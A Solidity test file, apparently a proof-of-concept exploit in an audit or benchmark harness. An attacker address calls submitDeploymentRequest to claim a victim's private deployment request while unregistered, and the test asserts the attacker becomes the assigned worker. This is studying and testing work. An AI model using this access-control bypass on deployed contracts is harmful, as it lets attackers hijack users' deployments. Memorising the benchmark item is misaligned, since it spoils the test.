// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L04_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant USER = address(0xCAFE);

    function _registerWorker() private {
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createPrivateRequest() private returns (bytes32 requestID) {
        vm.prank(USER);
        requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId,
            "base64Proposal",
            workerAddress,
            "https://server"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _victim(USER);
        _protocol(address(blueprint));

        _registerWorker();
        bytes32 requestID = _createPrivateRequest();

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")),
            projectId,
            requestID
        );

        bool ok = _bypass("unregisteredClaimsPrivateDeployment", address(blueprint), data);
        assertTrue(ok, "attacker could not claim private deployment request");

        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorkerAddr, ATTACKER, "attacker not assigned as worker");
    }
}
